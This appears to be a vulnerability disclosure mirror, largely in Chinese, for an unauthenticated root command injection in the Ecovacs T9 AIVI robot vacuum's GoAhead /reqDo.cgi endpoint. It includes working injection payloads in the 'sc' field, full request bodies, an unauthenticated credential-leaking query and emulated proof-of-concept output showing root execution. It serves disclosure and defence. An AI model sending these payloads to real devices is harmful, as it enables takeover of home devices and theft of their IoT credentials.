# Ecovacs T9 AIVI — unauthenticated /reqDo.cgi root RCE (CAN-2026-2043625)

**MITRE CAN:** CAN-2026-2043625
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror for the original report referenced in the request.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# FINDING-02: Ecovacs T9 AIVI — GoAhead `/reqDo.cgi` 无认证 root 命令执行（CWE-78）

**状态：运行时实锤（2026-11-16，aarch64 容器运行厂商 rootfs，无真机）** | 查重：Ecovacs 2024-25 批次（16 条，Dennis Giese）覆盖固件校验/确定性密钥/BLE/WiFi；**未覆盖 GoAhead/reqDo**

## 产品
- Ecovacs T9 AIVI 扫地机器人（hyg 型号 659yh8），固件 **1.4.9**（manifest: `T9AF_px30`, hw 1.0, 2021-07-23）
- 板载 ARM64（PX30）Linux；Web 服务为 **GoAhead 4.1.2**（厂商构建），启动命令：
  `goahead -v -r /etc/www/route.txt -a /etc/www/auth.txt --home /etc/www web 'http://*:8888'`（`/etc/rc.d/goahead.sh`，开机自启，绑全部接口）

## 漏洞
1. **路由表缺失鉴权**：`/etc/www/route.txt`
   - `route uri=/action handler=action`（无 auth）
   - `route uri=/ extension=cgi|fcgi|mycgi handler=cgi`（无 auth）
   - 仅 `/auth/basic/` 声明 basic 认证、`/` 走 form 登录重定向
2. **`/reqDo.cgi` 无认证可达**：GoAhead 将 `/reqDo.cgi` 映射到 `/etc/www/reqDo` 并执行，**不要求任何凭据**
3. **reqDo 解析 JSON 命令**（`parseJsonCmd`，键 `td`）：
   - `GetDevInfo` / `GetCredential` / `GetWCInfo` / `GetNetworkLog` / `SetFct` / `SetApConfig`
4. **`SetApConfig` 命令注入**：读取 JSON 字段 `sc`/`sck2`/`lb` 后**原样**拼入
   `td="SetApConfig" SSID="%s" PASSPHRASE="%s" sc="%s" sck2="%s" lb="%s" <bumbee_hook>`，
   再 `popen()` 执行（`cmd_system`）。SSID/PASSPHRASE 走 Base64（安全），但 `sc/sck2/lb` 未过滤：
   - 变体 A（命令替换）：`sc` = `$(id>/tmp/pwn_eco)` → root 执行
   - 变体 B（引号逃逸）：`sc` = `1";id>/tmp/pwn_eco2;echo "` → root 执行

## 运行时证据（2026-11-16）
- 无凭据请求 `POST /reqDo.cgi {"td":"GetDevInfo"}` → 200，返回设备 JSON（sn/mid/mach_pwd/wifi_mac/eco_iot 凭据字段）
- `POST /reqDo.cgi {"td":"SetApConfig","s":"ssid","p":"pass","sc":"$(id>/tmp/pwn_eco;hostname>>/tmp/pwn_eco)","sck2":"2","lb":"3"}` → `{"ret":"ok"}`；`/tmp/pwn_eco` = `uid=0 gid=0(root) groups=0(root)`
- 引号逃逸变体同样得到 uid=0
- 完整记录：`evidence_20261116.txt`（含 HTTP 响应、route.txt、启动脚本）

## 影响
- **未认证远程 root 命令执行**（GoAhead 以 root 运行），机器人同一网络内任意主机可完全控制设备（读凭据、改配置、装持久化）
- 结合 `GetDevInfo` 可在无认证情况下读取设备标识与 IoT 凭据字段
- CVSS 3.1：AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = **8.8 High**（若视为可路由网络 AV:N → 9.8；保守取 AV:A）

## 二进制指纹
- `etc/www/reqDo` sha256 `60c08cb0aa46d161d0336c4dc7592ff3f612bf72b6a8f941c78b51b872f15602`
- `usr/sbin/goahead` sha256 `4d952f6d87b25d5f9dc8a1b3bb5d3045e94d089eaefb6f0ed0ce04507296fdff`（GoAhead 4.1.2）
- `usr/lib/libgo.so` sha256 `49a13b16b938e468f51eff78f4e0700cc29dc629de2bd8ebfc7093cf5f6e41bf`

## 查重
- Ecovacs 2024-2025 批次 16 条 CVE（CVE-2024-52331、CVE-2025-30199/52325/52331/11147/12078 等）覆盖：固件签名/确定性密钥、BLE 静态密钥、WiFi 配网、TLS——**无 GoAhead `/reqDo.cgi`/`sc` 注入条目**（NVD 关键词检索 2026-11-16；NVD API 当时 503，改用公开批次清单比对 + 搜索引擎无命中）
- 与 T9 的 ROS master、adbkey、vsftpd 配置问题亦不同类

## 披露
- 厂商：Ecovacs（security@ecovacs.com，待发）
- CVE：MITRE CNA-LR（Ecovacs 非 CNA 或走厂商 CNA；单通道）
- 复现环境：aarch64 Debian 容器 + 厂商 rootfs chroot（脚本见 `emulate.sh`）
```

## Runtime PoC evidence

```
=== Ecovacs T9 AIVI (firmware 1.4.9) — GoAhead reqDo.cgi unauthenticated root RCE ===
Emulation: aarch64 container, vendor rootfs chroot, goahead 4.1.2 started with vendor rc.d/goahead.sh args
No credentials used in any request (no Authorization header).

--- 1) Unauthenticated GetDevInfo ---
HTTP/1.1 200 OK
Date: Mon Nov 16 10:57:33 2026
Transfer-Encoding: chunked
Connection: keep-alive
X-Frame-Options: SAMEORIGIN
Pragma: no-cache
Cache-Control: no-cache
connection:  close
Content-type: application/json

{"sn":"","mid":"","hw_arm":"","fw_arm":"","mach_pwd":"","wifi_mac":"","smart_type":["MQ_AP","WL_AP"],"iot_type":["eco_iot","dj_joylink_iot","ali_feiyan_iot"],"eco_iot":{"did":"","password":"","type":""},"dj_joylink_iot":{"uuid":"","mac":"","key":""},"ali_feiyan_iot":{"device_name":"","device_secret":"","product_key":""}}

--- 2) Unauthenticated SetApConfig command injection (command substitution in sc) ---
HTTP/1.1 200 OK
Date: Mon Nov 16 10:57:33 2026
Transfer-Encoding: chunked
Connection: keep-alive
X-Frame-Options: SAMEORIGIN
Pragma: no-cache
Cache-Control: no-cache
connection:  close
Content-type: application/json

{"ret":"ok"}

--- 3) Proof file written by root shell ---
uid=0 gid=0(root) groups=0(root)
cd05a8293805

--- 4) Second variant: quote break in sc ---
 sck2=2 lb=3 /etc/wifi/bumbee_hook.sh


uid=0 gid=0(root) groups=0(root)

--- 5) Route config (no auth on /action and on CGI route) ---
route uri=/action handler=action

route uri=/ extensions=jst,asp handler=jst
route uri=/ extension=cgi|fcgi|mycgi handler=cgi

route uri=/ methods=OPTIONS|TRACE handler=options
route uri=/auth/basic/ auth=basic abilities=create,edit,view
route uri=/ auth=form handler=continue redirect=401@/pub/login.html

--- 6) Startup command (binds all interfaces, no auth) ---
#!/bin/sh


load () {
    goahead -v -r /etc/www/route.txt -a /etc/www/auth.txt --home "/etc/www" web  'http://*:8888' &

}

unload () {
    killall goahead
}

case "$1" in
      start)
            load
             ;;
       stop)
            unload
             ;;
       restart)
            unload          
            load
             ;;
        *)
             echo "$0 <start/stop/restart>"
             ;;
esac
```
